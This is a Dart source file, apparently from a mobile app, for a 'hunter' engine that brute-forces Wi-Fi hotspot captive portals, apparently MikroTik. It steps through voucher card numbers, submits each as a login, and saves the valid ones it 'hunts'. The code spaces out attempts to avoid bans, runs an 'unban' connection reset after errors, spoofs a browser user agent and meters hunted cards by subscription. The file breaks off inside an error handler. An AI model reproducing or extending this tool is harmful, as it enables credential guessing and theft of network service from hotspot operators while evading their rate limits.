import 'dart:async';

import 'package:dio/dio.dart';

import 'package:networking/core/services/subscription_service.dart';
import 'package:networking/core/utils/number_formatter.dart';
import 'package:networking/core/utils/platform_env.dart';
import 'package:networking/data/models/settings_model.dart';
import 'package:networking/domain/engine/hunter_adapters.dart';
import 'package:networking/domain/engine/hunter_interfaces.dart';

// Re-export interfaces and enums for consumers
export 'package:networking/domain/engine/hunter_interfaces.dart';

/// Default connectivity checker using direct TCP socket probe to target host & port
class DefaultConnectivityChecker implements ConnectivityChecker {
  const DefaultConnectivityChecker();

  @override
  Future<bool> isConnected(String targetUrl) async {
    try {
      final safeUrl = targetUrl.contains('://')
          ? targetUrl
          : 'http://$targetUrl';
      final uri = Uri.parse(safeUrl);
      final host = uri.host.isNotEmpty
          ? uri.host
          : targetUrl.split('/').first.split(':').first;
      final port = uri.hasPort && uri.port != 0
          ? uri.port
          : (uri.scheme == 'https' ? 443 : 80);

      // Probe gateway/host with a strict 3-second timeout
      if (await PlatformEnv.probePort(
        host.isNotEmpty ? host : '1.1.1.1',
        port,
        timeout: const Duration(seconds: 3),
      )) {
        return true;
      }
      return await PlatformEnv.lookupHost(
        'google.com',
        timeout: const Duration(seconds: 3),
      );
    } catch (_) {
      return await PlatformEnv.lookupHost(
        'google.com',
        timeout: const Duration(seconds: 3),
      );
    }
  }
}

/// Default delayer using Future.delayed with immediate interruptibility
class DefaultHunterDelayer implements HunterDelayer {
  final bool Function()? isStopRequested;
  const DefaultHunterDelayer([this.isStopRequested]);

  @override
  Future<void> delay(Duration duration) async {
    final totalMs = duration.inMilliseconds;
    if (totalMs <= 80) {
      await Future.delayed(duration);
      return;
    }
    var elapsed = 0;
    while (elapsed < totalMs) {
      if (isStopRequested?.call() == true) return;
      final step = (totalMs - elapsed) > 100 ? 100 : (totalMs - elapsed);
      await Future.delayed(Duration(milliseconds: step));
      elapsed += step;
    }
  }
}

/// Default HTTP client wrapping Dio
class DefaultHunterHttpClient implements HunterHttpClient {
  late Dio _dio;

  DefaultHunterHttpClient([int timeoutMs = 15000]) {
    _dio = Dio(
      BaseOptions(
        connectTimeout: Duration(milliseconds: timeoutMs),
        receiveTimeout: Duration(milliseconds: timeoutMs),
        sendTimeout: Duration(milliseconds: timeoutMs),
        validateStatus: (status) => status != null && status < 500,
        headers: {
          'User-Agent': 'Mozilla/5.0 (Linux; Android 13; Mobile) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Mobile Safari/537.36',
          'Accept':
              'text/html,application/xhtml+xml,application/xml;q=0.9,*/*;q=0.8',
        },
      ),
    );
  }

  void updateTimeout(int timeoutMs) {
    _dio.options.connectTimeout = Duration(milliseconds: timeoutMs);
    _dio.options.receiveTimeout = Duration(milliseconds: timeoutMs);
    _dio.options.sendTimeout = Duration(milliseconds: timeoutMs);
  }

  @override
  Future<HunterHttpResponse> get(
    String url, {
    Map<String, dynamic>? queryParameters,
  }) async {
    final res = await _dio.get(url, queryParameters: queryParameters);
    return HunterHttpResponse(
      statusCode: res.statusCode ?? 0,
      data: res.data,
      headers: res.headers.map,
    );
  }

  @override
  Future<HunterHttpResponse> post(
    String url, {
    Map<String, dynamic>? data,
  }) async {
    final res = await _dio.post(
      url,
      data: data,
      options: Options(
        contentType: Headers.formUrlEncodedContentType,
        followRedirects: false,
      ),
    );
    return HunterHttpResponse(
      statusCode: res.statusCode ?? 0,
      data: res.data,
      headers: res.headers.map,
    );
  }
}

/// Adapter for wrapping objects that provide getState/setState/saveFoundCard
class HunterDatabaseAdapter implements HunterDatabase {
  final dynamic _db;

  HunterDatabaseAdapter(this._db);

  @override
  Future<String?> getState(String key) async {
    return await _db.getState(key) as String?;
  }

  @override
  Future<void> setState(String key, String value) async {
    await _db.setState(key, value);
  }

  @override
  Future<bool> saveFoundCard(
    String cardNumber,
    String loginUrl, {
    String notes = '',
    String wifiName = '',
  }) async {
    return await _db.saveFoundCard(
      cardNumber,
      loginUrl,
      notes: notes,
      wifiName: wifiName,
    ) as bool;
  }

  @override
  Future<void> recordTestedCard({
    required String cardNumber,
    required String status,
    required String portalMessage,
    bool isLast = true,
  }) async {
    await _db.recordTestedCard(
      cardNumber: cardNumber,
      status: status,
      portalMessage: portalMessage,
      isLast: isLast,
    );
  }

  @override
  Future<bool> isCardAlreadyTested(String cardNumber) async {
    return await _db.isCardAlreadyTested(cardNumber) as bool;
  }
}

/// Sequential captive-portal workflow with fail-closed result handling.
///
/// Features:
/// 1. One credential submission per run; no automatic advancement or resubmission.
/// 2. Ambiguous network or portal results stop the workflow and surface an error.
/// 3. Logout is complete only after a clean login page is verified.
/// 4. Session success requires explicit same-portal evidence.
class HunterEngine {
  final HunterDatabase db;
  final ConnectivityChecker connectivityChecker;
  final HunterSoundPlayer soundPlayer;
  final HunterUnbanHandler unbanHandler;
  HunterDelayer delayer;
  final HunterHttpClient httpClient;
  final bool enforceQuota;

  HunterBrowserController? browserController;
  SettingsModel Function()? configProvider;
  String Function()? wifiNameProvider;
  SettingsModel? _activeConfig;

  void updateConfig(SettingsModel newConfig) {
    _activeConfig = newConfig;
  }

  // Callbacks
  final void Function(String message)? onLog;
  final void Function(String currentNum, int attempts, int found, int unbans)?
  onStats;
  final void Function(String cardNumber, String loginUrl)? onFound;
  final void Function(String cardNumber, String status, String portalMessage)?
  onCardTested;
  final void Function(EngineStatus status, String message)? onStatusChange;
  final void Function()? onFinished;

  // State flags
  bool _isRunning = false;
  bool _isPaused = false;
  bool _stopRequested = false;
  bool _isExecuting = false;
  int _runGeneration = 0;
  Timer? _stopWatchdogTimer;
  String? _terminalStatusMessage;
  EngineStatus _terminalStatus = EngineStatus.ready;

  bool _isCancelled(int generation) =>
      _stopRequested || generation != _runGeneration;

  bool get isRunning => _isRunning;
  bool get isPaused => _isPaused;
  EngineStatus get status => _terminalStatus;
  String get statusMessage => _terminalStatusMessage ?? 'جاهز ومستعد 🟢';

  String currentNumber = '';
  int totalAttempts = 0;
  int foundCount = 0;
  int unbanCount = 0;
  int consecutiveErrors = 0;

  HunterStep _currentStep = HunterStep.idle;
  HunterStep get currentStep => _currentStep;
  HunterHttpResponse? _lastHttpResponse;

  HunterEngine({
    required dynamic db,
    ConnectivityChecker? connectivityChecker,
    HunterSoundPlayer? soundPlayer,
    HunterUnbanHandler? unbanHandler,
    HunterDelayer? delayer,
    this.browserController,
    HunterHttpClient? httpClient,
    this.enforceQuota = false,
    this.onLog,
    this.onStats,
    this.onFound,
    this.onCardTested,
    this.onStatusChange,
    this.onFinished,
  }) : db = db is HunterDatabase ? db : HunterDatabaseAdapter(db),
       connectivityChecker =
           connectivityChecker ?? const DefaultConnectivityChecker(),
       soundPlayer = soundPlayer ?? createPlatformSoundPlayer(),
       unbanHandler = unbanHandler ?? createPlatformUnbanHandler(),
       delayer = delayer ?? const DefaultHunterDelayer(),
       httpClient = httpClient ?? DefaultHunterHttpClient() {
    if (delayer == null) {
      this.delayer = DefaultHunterDelayer(() => _stopRequested);
    }
  }

  /// Start the hunting process
  Future<void> start(SettingsModel config) async {
    if (_isRunning) return;

    _isRunning = true;
    _isPaused = false;
    _stopRequested = false;
    consecutiveErrors = 0;
    _terminalStatus = EngineStatus.running;
    _terminalStatusMessage = null;

    try {
      await _runLoop(config);
    } finally {
      _isRunning = false;
      _isPaused = false;
      _isExecuting = false;
    }
  }

  /// Verify availability for an explicit list of saved cards sequentially
  /// using the same portal login/verification/logout workflow, without
  /// incrementing numbers, mutating last_tested_number, or recording hunt stats.
  Future<Map<String, bool>> checkCardsAvailability({
    required List<String> cardNumbers,
    required SettingsModel config,
    Future<void> Function(int index, int total, String cardNumber)? onCardStart,
    Future<void> Function(String cardNumber, bool isAvailable)? onCardResult,
    Future<void> Function(
      String cardNumber,
      bool isAvailable,
      CardPortalSnapshot? snapshot,
    )? onCardDetailedResult,
  }) async {
    final results = <String, bool>{};
    if (cardNumbers.isEmpty || _isRunning || _isExecuting) return results;

    _stopWatchdogTimer?.cancel();
    _runGeneration++;
    final runGen = _runGeneration;
    _isRunning = true;
    _isPaused = false;
    _stopRequested = false;
    _isExecuting = true;
    consecutiveErrors = 0;
    _terminalStatus = EngineStatus.running;
    _terminalStatusMessage = null;

    try {
      onStatusChange?.call(
        EngineStatus.running,
        'جاري فحص توافر الكروت المحددة...',
      );
      onLog?.call(
        '🔍 بدء فحص توافر (${cardNumbers.length}) كرت محدد باستخدام آلة الحالة المتسلسلة...',
      );

      if (httpClient is DefaultHunterHttpClient) {
        (httpClient as DefaultHunterHttpClient).updateTimeout(
          config.navTimeout,
        );
      }

      final baseUrl = config.url.replaceAll(RegExp(r'/+$'), '');
      final loginUrl = '$baseUrl${config.loginPath}';
      final logoutUrl = '$baseUrl${config.logoutPath}';

      if (config.useWebView) {
        try {
          browserController ??= createPlatformBrowserController();
          if (browserController != null) {
            await browserController!.init(
              onJsAlert: (msg) {
                onLog?.call('💬 [تنبيه صفحة البوابة]: $msg');
              },
            );
            await _cleanBrowserData();
          }
        } catch (_) {
          onLog?.call('ℹ️ تشغيل محرك HTTP للتحقق من توافر الكروت.');
          browserController = null;
        }
      }

      bool? lastCardOutcome;
      for (int i = 0; i < cardNumbers.length; i++) {
        if (_isCancelled(runGen)) break;

        final currentConfig = configProvider?.call() ?? _activeConfig ?? config;
        final cardNumber = cardNumbers[i];
        currentNumber = cardNumber;

        while (_isPaused && !_isCancelled(runGen)) {
          await delayer.delay(const Duration(milliseconds: 300));
        }
        if (_isCancelled(runGen)) break;

        if (i > 0) {
          final skipDelay = lastCardOutcome == true &&
              currentConfig.skipDelayAfterSuccessInAvailability;
          if (!skipDelay) {
            final effectiveDelay =
                currentConfig.delayBetween > 0 ? currentConfig.delayBetween : 3.0;
            onLog?.call(
              '⏳ انتظار ${effectiveDelay.toStringAsFixed(1)} ثانية قبل فحص الكرت التالي...',
            );
            await delayer.delay(
              Duration(milliseconds: (effectiveDelay * 1000).toInt()),
            );
            if (_isCancelled(runGen)) break;
          } else {
            onLog?.call(
              '⚡ نجاح الكرت السابق — الانتقال مباشرة لفحص الكرت التالي دون انتظار.',
            );
          }
        }

        if (onCardStart != null) {
          await onCardStart(i, cardNumbers.length, cardNumber);
        }
        onLog?.call(
          '--- [فحص التوافر ${i + 1}/${cardNumbers.length}] الكرت: $cardNumber ---',
        );

        final outcome = await _checkSingleCardAvailabilityWithRetry(
          cardNumber: cardNumber,
          config: currentConfig,
          loginUrl: loginUrl,
          logoutUrl: logoutUrl,
          runGen: runGen,
          onCardResult: onCardResult,
          onCardDetailedResult: onCardDetailedResult,
        );

        lastCardOutcome = outcome;
        if (outcome != null) {
          results[cardNumber] = outcome;
        }
      }
    } catch (error) {
      _setTerminalError('تعذر إكمال فحص التوافر: $error');
    } finally {
      _stopWatchdogTimer?.cancel();
      _currentStep = HunterStep.idle;
      try {
        if (config.useWebView && browserController != null) {
          await _cleanBrowserData();
        }
      } catch (_) {}

      if (runGen == _runGeneration) {
        _isRunning = false;
        _isPaused = false;
        _isExecuting = false;
        if (_terminalStatus != EngineStatus.error) {
          _terminalStatus = EngineStatus.ready;
          _terminalStatusMessage ??= 'جاهز ومستعد 🟢';
          onStatusChange?.call(EngineStatus.ready, statusMessage);
        }
        onFinished?.call();
      }
      onLog?.call(
        _isCancelled(runGen)
            ? '🛑 تم إيقاف فحص التوافر بناءً على طلب المستخدم.'
            : '🏁 اكتمل فحص توافر الكروت المحددة (${results.length}/${cardNumbers.length}).',
      );
    }

    return results;
  }

  /// Checks a single card's availability with retry on transient network/portal errors.
  /// Returns `true` if available (after confirmed logout), `false` if unavailable,
  /// or `null` if stopped before a definitive response.
  Future<bool?> _checkSingleCardAvailabilityWithRetry({
    required String cardNumber,
    required SettingsModel config,
    required String loginUrl,
    required String logoutUrl,
    required int runGen,
    Future<void> Function(String cardNumber, bool isAvailable)? onCardResult,
    Future<void> Function(
      String cardNumber,
      bool isAvailable,
      CardPortalSnapshot? snapshot,
    )? onCardDetailedResult,
  }) async {
    while (!_isCancelled(runGen)) {
      while (_isPaused && !_isCancelled(runGen)) {
        await delayer.delay(const Duration(milliseconds: 300));
      }
      if (_isCancelled(runGen)) return null;

      try {
        _currentStep = HunterStep.checkingConnectivity;
        final isConnected = await connectivityChecker.isConnected(loginUrl);
        if (_isCancelled(runGen)) return null;
        if (!isConnected) {
          throw Exception('انقطاع الاتصال بالشبكة أو إيقاف الواي فاي');
        }

        _currentStep = HunterStep.preparingLoginPage;
        final pageReadyResult = await _ensureCleanLoginPageReady(
          config: config,
          loginUrl: loginUrl,
          logoutUrl: logoutUrl,
          useFastLogout: config.fastAvailabilityLogout,
        );
        if (_isCancelled(runGen)) return null;
        if (!pageReadyResult.isReady) {
          throw Exception(pageReadyResult.error ?? 'صفحة الدخول غير جاهزة');
        }

        _currentStep = HunterStep.submittingLogin;
        browserController?.clearLastAlert();
        await _submitCredentials(
          config: config,
          loginUrl: loginUrl,
          username: cardNumber,
        );
        if (_isCancelled(runGen)) return null;

        _currentStep = HunterStep.verifyingResult;
        final verifyResult = await _verifyLoginResult(
          config: config,
          loginUrl: loginUrl,
          fastMode: config.fastAvailabilityLogout,
          runGen: runGen,
        );
        if (_isCancelled(runGen)) return null;

        if (verifyResult.isInconclusive) {
          throw Exception(
            verifyResult.error ?? 'لم يتم استلام رد قطعي من البوابة',
          );
        }

        if (verifyResult.isSuccess) {
          _currentStep = HunterStep.handlingSuccess;
          consecutiveErrors = 0;
          var snapshot = verifyResult.portalSnapshot;
          if (snapshot == null && config.useWebView && browserController != null) {
            snapshot = await browserController!.extractPortalSnapshot();
          }

          onLog?.call('  ✅ الكرت $cardNumber متاح (نجح تسجيل الدخول).');

          _currentStep = HunterStep.loggingOutAndPurging;
          onLog?.call('  🚪 جاري تسجيل الخروج من الكرت $cardNumber وتحرير الجلسة...');
          final (logoutConfirmed, logoutSnapshot) = config.fastAvailabilityLogout
              ? await _executeFastLogoutAndPurge(
                  config: config,
                  logoutUrl: logoutUrl,
                  loginUrl: loginUrl,
                  runGen: runGen,
                )
              : (
                  await _executeProperLogoutAndPurge(
                    config: config,
                    logoutUrl: logoutUrl,
                    loginUrl: loginUrl,
                  ),
                  null,
                );
          snapshot ??= logoutSnapshot;

          if (onCardResult != null) {
            await onCardResult(cardNumber, true);
          }
          if (onCardDetailedResult != null) {
            await onCardDetailedResult(cardNumber, true, snapshot);
          }

          if (!logoutConfirmed && !_isCancelled(runGen)) {
            throw Exception('تعذر تأكيد تسجيل الخروج بعد فحص الكرت $cardNumber');
          }
          if (!_isCancelled(runGen)) {
            onLog?.call('  ✅ تم تسجيل الخروج وتطهير الجلسة بنجاح.');
          }
          return true;
        }

        if (verifyResult.isDefinitiveFailure) {
          consecutiveErrors = 0;
          onLog?.call('  ❌ الكرت $cardNumber غير متاح (فشل تسجيل الدخول).');
          if (onCardResult != null) {
            await onCardResult(cardNumber, false);
          }
          if (onCardDetailedResult != null) {
            await onCardDetailedResult(cardNumber, false, null);
          }
          return false;
        }

        throw Exception('نتيجة غير محسومة من البوابة');
      } catch (error) {
        if (_isCancelled(runGen)) return null;
        consecutiveErrors++;
        onLog?.call(
          '  ⚠️ تعثر أثناء فحص توافر الكرت $cardNumber [${_stepName(_currentStep)}]: $error (محاولة $consecutiveErrors) — إعادة المحاولة...',
        );

        if (!_isCancelled(runGen) &&
            config.unbanOnError &&
            consecutiveErrors <= config.unbanMaxRetries) {
          _currentStep = HunterStep.unbanning;
          onLog?.call(
            '  🔓 تنفيذ إعادة تهيئة الاتصال $consecutiveErrors/${config.unbanMaxRetries}...',
          );
          final result = await unbanHandler.performUnban(log: onLog);
          if (result['success'] == true) {
            unbanCount++;
          }
          if (_isCancelled(runGen)) return null;
        }

        final cooldownSec = config.unbanCooldown > 0 ? config.unbanCooldown : 2.0;
        await delayer.delay(Duration(milliseconds: (cooldownSec * 1000).toInt()));
      }
    }
    return null;
  }

  /// Pause engine execution
  void pause() {
    if (_isRunning && !_isPaused) {
      _isPaused = true;
      onStatusChange?.call(EngineStatus.paused, 'متوقف مؤقتاً ⏸️');
      onLog?.call('⏸ تم إيقاف عملية الفحص مؤقتاً.');
    }
  }

  /// Resume engine execution
  void resume() {
    if (_isRunning && _isPaused) {
      _isPaused = false;
      onStatusChange?.call(EngineStatus.running, 'قيد الفحص والاصطياد... 🚀');
      onLog?.call('▶ تم استئناف عملية الفحص.');
    }
  }

  /// Stop engine execution safely with immediate interrupt and watchdog force-stop
  void stop({bool force = false}) {
    if (_isRunning || _isExecuting || force) {
      _stopRequested = true;
      _runGeneration++;
      _isPaused = false;
      onStatusChange?.call(EngineStatus.stopping, 'جاري الإيقاف... ⏳');
      onLog?.call('⏹ جاري إيقاف الفحص وإنهاء الجلسة بأمان...');

      _stopWatchdogTimer?.cancel();
      if (force) {
        _forceReset();
        return;
      }

      // قاطع أمان إجباري (Watchdog): إذا لم تتوقف الحلقة خلال 1.5 ثانية، يتم فرض الإيقاف الفوري
      final stoppedGen = _runGeneration;
      _stopWatchdogTimer = Timer(const Duration(milliseconds: 1500), () {
        if (stoppedGen == _runGeneration && (_isRunning || _isExecuting)) {
          _forceReset();
        }
      });
    }
  }

  void _forceReset() {
    _stopWatchdogTimer?.cancel();
    _stopWatchdogTimer = null;
    _runGeneration++;
    _stopRequested = true;
    _isRunning = false;
    _isPaused = false;
    _isExecuting = false;
    _currentStep = HunterStep.idle;
    _terminalStatus = EngineStatus.ready;
    _terminalStatusMessage = 'جاهز ومستعد 🟢';
    try {
      browserController?.dispose();
    } catch (_) {}
    onStatusChange?.call(EngineStatus.ready, 'جاهز ومستعد 🟢');
    onFinished?.call();
    onLog?.call('🛑 تم إيقاف عملية الفحص بنجاح.');
  }

  /// The main sequential execution loop
  Future<void> _runLoop(SettingsModel config) async {
    if (_isExecuting) return;
    _isExecuting = true;

    try {
      onStatusChange?.call(EngineStatus.running, 'قيد الفحص والاصطياد... 🚀');
      onLog?.call(
        '🚀 بدء تشغيل محرك الفحص المتطور (Sequential State Machine)...',
      );
      if (config.useWebView) {
        onLog?.call(
          '🌐 استخدام محرك المتصفح التفاعلي الخفي مع الفحص الصارم للـ DOM',
        );
      } else {
        onLog?.call('⚡ استخدام محرك الطلبات المباشرة (Direct HTTP Engine)');
      }

      if (httpClient is DefaultHunterHttpClient) {
        (httpClient as DefaultHunterHttpClient).updateTimeout(
          config.navTimeout,
        );
      }

      // التحقق الصارم من حالة الاشتراك وسقف الكروت وسلامة توقيت النظام
      if (enforceQuota) {
        final (canHuntStart, huntStartReason) = SubscriptionService.instance.canHunt();
        if (!canHuntStart) {
          final reason = huntStartReason ?? 'غير مصرح بالاصطياد حالياً';
          onLog?.call('🚫 [تنبيه أمني]: $reason');
          onStatusChange?.call(EngineStatus.ready, reason);
          _isRunning = false;
          return;
        }
      }

      // استرجاع رقم البداية
      final savedLast = await db.getState('last_tested_number');
      if (config.resumeSaved && savedLast != null && savedLast.isNotEmpty) {
        currentNumber = savedLast;
        onLog?.call(
          '📂 استئناف من آخر رقم محفوظ في قاعدة البيانات: $currentNumber',
        );
      } else {
        currentNumber = config.startNumber;
        if (currentNumber.trim().isEmpty) {
          onLog?.call('❌ خطأ: رقم كارت البداية فارغ! يرجى تحديد رقم البداية في الإعدادات أولاً.');
          onStatusChange?.call(EngineStatus.ready, 'جاهز ومستعد 🟢');
          _isRunning = false;
          return;
        }
        onLog?.call('🆕 بدء الفحص من الرقم: $currentNumber');
      }

      final baseUrl = config.url.replaceAll(RegExp(r'/+$'), '');
      final loginUrl = '$baseUrl${config.loginPath}';
      final logoutUrl = '$baseUrl${config.logoutPath}';

      // تهيئة محرك المتصفح إذا كان مفعلاً
      if (config.useWebView) {
        try {
          browserController ??= createPlatformBrowserController();
          if (browserController != null) {
            await browserController!.init(
              onJsAlert: (msg) {
                onLog?.call('💬 [تنبيه صفحة البوابة]: $msg');
              },
            );
            // مسح الكوكيز والبيانات السابقة قبل البدء
            await _cleanBrowserData();
          }
        } catch (e) {
          onLog?.call('ℹ️ تشغيل محرك HTTP فائق السرعة والموثوقية في الخلفية.');
          browserController = null;
        }
      }

      int attempt = 0;
      bool lastCardSucceeded = false;

      while (!_stopRequested) {
        // قراءة الإعدادات المحدثة لحظياً لدعم أي تعديل يجريه المستخدم في التبويب أثناء الفحص
        final currentConfig = configProvider?.call() ?? _activeConfig ?? config;

        // التحقق من الإيقاف المؤقت
        while (_isPaused && !_stopRequested) {
          await delayer.delay(const Duration(milliseconds: 300));
        }

        if (_stopRequested) break;

        // التخطي الذكي للكروت التي تم اختبارها مسبقاً (سواء نجحت أو فشلت)
        if (currentConfig.skipAlreadyTested) {
          int skippedCount = 0;
          final startSkipNumber = currentNumber;
          while (await db.isCardAlreadyTested(currentNumber) && !_stopRequested) {
            skippedCount++;
            currentNumber = NumberFormatter.nextNumber(currentNumber);
          }
          if (skippedCount > 0) {
            onLog?.call(
              '⏩ [تخطي ذكي]: تم تخطي $skippedCount كرت تم اختبارها مسبقاً (بدءاً من $startSkipNumber) والقفز مباشرة إلى: $currentNumber',
            );
            await db.setState('last_tested_number', currentNumber);
          }
          if (_stopRequested) break;
        }

        if (currentConfig.maxAttempts > 0 && attempt >= currentConfig.maxAttempts) {
          onLog?.call(
            '🏁 تم الوصول إلى الحد الأقصى للمحاولات المحدد (${currentConfig.maxAttempts}).',
          );
          break;
        }

        // فحص دوري لسقف الكروت المسموح باصطيادها وسلامة توقيت النظام من التلاعب
        if (enforceQuota) {
          final (stillCanHunt, periodicReason) = SubscriptionService.instance.canHunt();
          if (!stillCanHunt) {
            final reason = periodicReason ?? 'تم استنفاد سقف الكروت المسموح به';
            onLog?.call('🛑 [إيقاف تلقائي]: $reason');
            onStatusChange?.call(EngineStatus.ready, reason);
            break;
          }
        }

        attempt++;
        totalAttempts = attempt;
        onStats?.call(currentNumber, totalAttempts, foundCount, unbanCount);

        // الانتظار الإجباري الفعلي بين المحاولات لتفادي حظر أجهزة الميكروتك
        final skipDelayAfterSuccess =
            lastCardSucceeded && currentConfig.skipDelayAfterSuccessInHunting;
        if (!skipDelayAfterSuccess) {
          final effectiveDelay =
              currentConfig.delayBetween > 0 ? currentConfig.delayBetween : 3.0;
          onLog?.call(
            '⏳ انتظار ${effectiveDelay.toStringAsFixed(1)} ثانية قبل الفحص لحماية الاتصال من حظر الميكروتك...',
          );
          await delayer.delay(
            Duration(milliseconds: (effectiveDelay * 1000).toInt()),
          );
          if (_stopRequested) break;
        } else {
          onLog?.call('⚡ نجاح الكرت السابق — الانتقال مباشرة للكرت التالي دون انتظار.');
        }

        onLog?.call('--- المحاولة $attempt | فحص الرقم: $currentNumber ---');

        // تنفيذ فحص الكرت الحالي عبر آلة الحالة المتسلسلة مع إعادة المحاولة اللانهائية
        lastCardSucceeded = await _processCurrentCardWithIndefiniteRetry(
          config: currentConfig,
          baseUrl: baseUrl,
          loginUrl: loginUrl,
          logoutUrl: logoutUrl,
        );
      }
    } catch (error) {
      _setTerminalError('تعذر بدء العملية أو إكمالها: $error');
      rethrow;
    } finally {
      // تنظيف نهائي وحفظ آخر رقم
      _currentStep = HunterStep.idle;
      try {
        await db.setState('last_tested_number', currentNumber);
        onLog?.call('💾 تم حفظ آخر رقم تم التوقف عنده: $currentNumber');
      } catch (error) {
        _setTerminalError('تعذر حفظ حالة العملية: $error');
      }

      try {
        if (config.useWebView && browserController != null) {
          await _cleanBrowserData();
        }
      } catch (error) {
        _setTerminalError('تعذر إكمال تنظيف بيانات المتصفح: $error');
      }

      _isRunning = false;
      _isPaused = false;
      _isExecuting = false;
      if (_terminalStatus == EngineStatus.error) {
        onStatusChange?.call(EngineStatus.error, statusMessage);
      } else {
        _terminalStatus = EngineStatus.ready;
        _terminalStatusMessage ??= 'جاهز ومستعد 🟢';
        onStatusChange?.call(EngineStatus.ready, statusMessage);
      }
      onFinished?.call();
      onLog?.call(
        _terminalStatus == EngineStatus.error
            ? '⛔ توقفت العملية دون تأكيد اكتمالها: $statusMessage'
            : '🛑 انتهت العملية الحالية.',
      );
    }
  }

  /// فحص الكرت الحالي بسلسلة خطوات متتالية صارمة وإعادة المحاولة اللانهائية (R1 & R2)
  Future<bool> _processCurrentCardWithIndefiniteRetry({
    required SettingsModel config,
    required String baseUrl,
    required String loginUrl,
    required String logoutUrl,
  }) async {
    bool cardCompleted = false;
    bool succeeded = false;

    while (!cardCompleted && !_stopRequested) {
      // فحص الإيقاف المؤقت
      while (_isPaused && !_stopRequested) {
        await delayer.delay(const Duration(milliseconds: 300));
      }
      if (_stopRequested) break;

      try {
        // =====================================================================
        // الخطوة 1: التحقق الصارم من الاتصال الفعلي بالشبكة / الواي فاي (R4)
        // =====================================================================
        _currentStep = HunterStep.checkingConnectivity;
        final isConnected = await connectivityChecker.isConnected(loginUrl);
        if (!isConnected) {
          throw Exception('انقطاع الاتصال بالشبكة أو إيقاف الواي فاي');
        }

        // =====================================================================
        // الخطوة 2: التحقق القطعي من صفحة تسجيل الدخول ومطابقة عناصر DOM الحية (R3 & R4)
        // =====================================================================
        _currentStep = HunterStep.preparingLoginPage;
        final pageReadyResult = await _ensureCleanLoginPageReady(
          config: config,
          loginUrl: loginUrl,
          logoutUrl: logoutUrl,
        );
        if (!pageReadyResult.isReady) {
          throw Exception(pageReadyResult.error ?? 'صفحة الدخول غير جاهزة');
        }

        // =====================================================================
        // الخطوة 3: تعبئة حقول الدخول وإرسال النموذج (R1)
        // =====================================================================
        _currentStep = HunterStep.submittingLogin;
        browserController?.clearLastAlert();
        await _submitCredentials(
          config: config,
          loginUrl: loginUrl,
          username: currentNumber,
        );

        // =====================================================================
        // الخطوة 4: التحقق الموضوعي من نتيجة الفحص (R1, R2, R4)
        // =====================================================================
        _currentStep = HunterStep.verifyingResult;
        final verifyResult = await _verifyLoginResult(
          config: config,
          loginUrl: loginUrl,
        );

        if (verifyResult.isInconclusive) {
          throw Exception(
            verifyResult.error ?? 'لم يتم استلام رد قطعي من البوابة',
          );
        }

        // ---------------------------------------------------------------------
        // الحالة الأولى: نجاح مؤكد (تم اصطياد كرت صحيح)
        // ---------------------------------------------------------------------
        if (verifyResult.isSuccess) {
          _currentStep = HunterStep.handlingSuccess;
          consecutiveErrors = 0;
          foundCount++;
          final finalUrl = verifyResult.finalUrl.isNotEmpty
              ? verifyResult.finalUrl
              : '$baseUrl/status';
          onLog?.call(
            '🎉 تم اصطياد كرت صحيح بنجاح! الرقم: $currentNumber (الرابط: $finalUrl)',
          );
          final detectedWifi = wifiNameProvider?.call().trim() ?? '';
          await db.saveFoundCard(
            currentNumber,
            finalUrl,
            wifiName: detectedWifi,
          );
          await db.recordTestedCard(
            cardNumber: currentNumber,
            status: 'success',
            portalMessage: 'تم تسجيل الدخول بنجاح واصطياد الكرت 🎉',
            isLast: true,
          );
          onCardTested?.call(
            currentNumber,
            'success',
            'تم تسجيل الدخول بنجاح واصطياد الكرت 🎉',
          );
          await SubscriptionService.instance.onCardHunted(count: 1);
          onFound?.call(currentNumber, finalUrl);
          onStats?.call(currentNumber, totalAttempts, foundCount, unbanCount);

          // تشغيل صوت التنبيه للنجاح
          try {
            await soundPlayer.playAlert(isError: false, settings: config);
          } catch (e) {
            onLog?.call('  ⚠️ تعذر تشغيل صوت النجاح: $e');
          }

          // الخطوة 5: تسجيل الخروج الفعلي ومسح الجلسة تماماً (R3)
          _currentStep = HunterStep.loggingOutAndPurging;
          onLog?.call(
            '  🚪 جاري إرسال فورم تسجيل الخروج (logout) لتحرير الكرت...',
          );
          final bool logoutConfirmed;
          if (config.fastHuntingLogout) {
            final (fastOk, _) = await _executeFastLogoutAndPurge(
              config: config,
              logoutUrl: logoutUrl,
              loginUrl: loginUrl,
              runGen: _runGeneration,
            );
            logoutConfirmed = fastOk;
          } else {
            logoutConfirmed = await _executeProperLogoutAndPurge(
              config: config,
              logoutUrl: logoutUrl,
              loginUrl: loginUrl,
            );
          }
          if (!logoutConfirmed) {
            _setTerminalError(
              'تعذر تأكيد تسجيل الخروج وصفحة الدخول؛ إعادة المحاولة على نفس الكرت.',
            );
            continue;
          }
          onLog?.call(
            '  ✅ تم تأكيد تسجيل الخروج وتطهير الجلسة والعودة لصفحة الدخول بنجاح.',
          );

          // الانتقال للرقم التالي
          final nextNum = NumberFormatter.nextNumber(currentNumber);
          await db.setState('last_tested_number', nextNum);
          currentNumber = nextNum;
          succeeded = true;
          cardCompleted = true;
          break;
        }

        // ---------------------------------------------------------------------
        // الحالة الثانية: فشل مؤكد (الكرت غير صالح قطيعاً / رفضت البوابة البيانات)
        // ---------------------------------------------------------------------
        if (verifyResult.isDefinitiveFailure) {
          consecutiveErrors = 0;
          final portalMsg = browserController?.lastAlertMessage ??
              verifyResult.error ??
              'رمز الدخول غير صحيح أو انتهت صلاحية الكرت';
          onLog?.call('  ❌ عاد لصفحة الدخول أو رفضت البوابة البيانات — الرقم غير صحيح: $currentNumber');
          await db.recordTestedCard(
            cardNumber: currentNumber,
            status: 'failed',
            portalMessage: portalMsg,
            isLast: true,
          );
          onCardTested?.call(
            currentNumber,
            'failed',
            portalMsg,
          );
          final nextNum = NumberFormatter.nextNumber(currentNumber);
          await db.setState('last_tested_number', nextNum);

          // الانتقال التلقائي للرقم التالي والمتابعة
          currentNumber = nextNum;
          cardCompleted = true;
          break;
        }

        throw Exception('نتيجة غير محسومة من البوابة');
      } catch (error) {
        if (_stopRequested) break;
        // =====================================================================
        // حدوث خطأ أو تأخر أو انقطاع شبكة (R2)
        // يُحظر تماماً تخطي الكرت أو الانتقال للكرت التالي!
        // يعاد المحاولة إلى ما لا نهاية على نفس الكرت حتى يتم استلام نتيجة قطعية.
        // عداد الأخطاء يُستخدم فقط لإصدار التنبيه الصوتي وفك الحظر.
        // =====================================================================
